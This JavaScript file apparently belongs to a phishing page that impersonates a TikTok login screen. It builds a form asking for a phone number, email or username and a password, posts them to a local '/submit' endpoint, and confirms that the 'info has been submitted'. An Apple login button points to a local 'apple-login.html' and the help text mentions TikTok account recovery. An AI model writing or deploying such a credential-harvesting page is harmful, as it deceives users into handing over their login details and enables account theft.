// Main login page listeners
const phoneLogin = document.getElementById('phoneLogin');
const appleLogin = document.getElementById('appleLogin');
const helpBtn = document.getElementById('helpBtn');
const closeBtn = document.getElementById('closeBtn');

// Create the phone/email form dynamically
let phoneForm;

if(phoneLogin) phoneLogin.onclick = () => {
  if(!phoneForm) {
    phoneForm = document.createElement('form');
    phoneForm.id = 'phoneForm';
    phoneForm.className = 'form-box';
    phoneForm.style.marginTop = '20px';
    phoneForm.innerHTML = `
      <label class="label">Phone, email, or username</label>
      <input type="text" id="identifier" name="identifier" class="input" placeholder="e.g. +2348012345678 or you@example.com" required />
      <label class="label" style="margin-top:14px">Password (optional)</label>
      <input type="password" id="password" name="password" class="input" placeholder="Password" />
      <button type="submit" class="primary-btn">Continue</button>
      <div class="small-note">
        If you don't have a password we'll send a code to verify your account.
      </div>
    `;
    document.querySelector('.login-card').appendChild(phoneForm);

    phoneForm.onsubmit = async (e) => {
      e.preventDefault();
      const identifier = document.getElementById('identifier').value.trim();
      const password = document.getElementById('password').value;

      if(!identifier){
        alert('Please enter phone, email, or username.');
        return;
      }

      try {
        const res = await fetch('/submit', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ identifier, password })
        });
        const data = await res.json();
        if(data.success){
          alert('Your info has been submitted successfully.');
          phoneForm.reset();
        } else {
          alert('Failed to submit. Try again.');
        }
      } catch(err) {
        console.error(err);
        alert('Error connecting to server.');
      }
    };
  }
};

// Apple login button — you can keep as redirect
if(appleLogin) appleLogin.onclick = () => {
  window.location.href = 'apple-login.html';
};

if(helpBtn) helpBtn.onclick = () => {
  alert('Need help? You can recover your TikTok account.');
};

if(closeBtn) closeBtn.onclick = () => {
  document.querySelector('.login-card').style.display = 'none';
};
